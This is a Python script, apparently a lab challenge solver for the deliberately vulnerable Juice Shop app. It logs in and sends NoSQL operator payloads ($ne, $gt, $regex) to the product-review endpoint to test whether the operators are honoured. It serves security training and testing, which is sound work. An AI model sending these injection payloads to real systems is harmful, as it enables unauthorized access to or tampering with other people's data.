#!/usr/bin/env python3
"""
juice_challenge_07_nosql_injection_reviews.py — NoSQL injection on product reviews.

Juice Shop's review endpoints accept a JSON body that is passed to the data
layer. A normal review (baseline) sends a plain string; the attack sends
MongoDB-style operators ($ne, $gt) to see whether they are honoured.
Run: python3 juice_challenge_07_nosql_injection_reviews.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="NoSQL injection on product reviews")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    u = jc.known_users(cfg)[0]
    token = jc.login(base, u["email"], u["password"], jc.consumer_headers(807), tout) or "anonymous"
    hdrs = jc.auth_headers(token, jc.consumer_headers(807))
    hdrs["Content-Type"] = "application/json"
    product = 1

    # baseline: a plain-string review
    r = requests.put(f"{base}/rest/products/{product}/reviews",
                     json={"message": "Baseline normal review.", "author": u["email"]},
                     headers=hdrs, timeout=tout)
    print(f"baseline  PUT review (plain string)  -> HTTP {r.status_code}")

    # attack: NoSQL operator payloads
    payloads = [
        {"message": {"$ne": None}, "author": "attacker"},
        {"message": {"$gt": ""}, "author": "attacker"},
        {"message": {"$regex": ".*"}, "author": "attacker"},
    ]
    for p in payloads:
        try:
            r = requests.put(f"{base}/rest/products/{product}/reviews", json=p, headers=hdrs, timeout=tout)
        except requests.RequestException as e:
            print(f"nosqli    {str(p):45} -> error: {e}")
            continue
        print(f"nosqli    {str(p):45} -> HTTP {r.status_code} {'[OPERATOR HONORED]' if r.status_code in (200,201) else ''}")

    print("\nDone — NoSQL injection pattern exercised on /rest/products/{id}/reviews.")


if __name__ == "__main__":
    main()
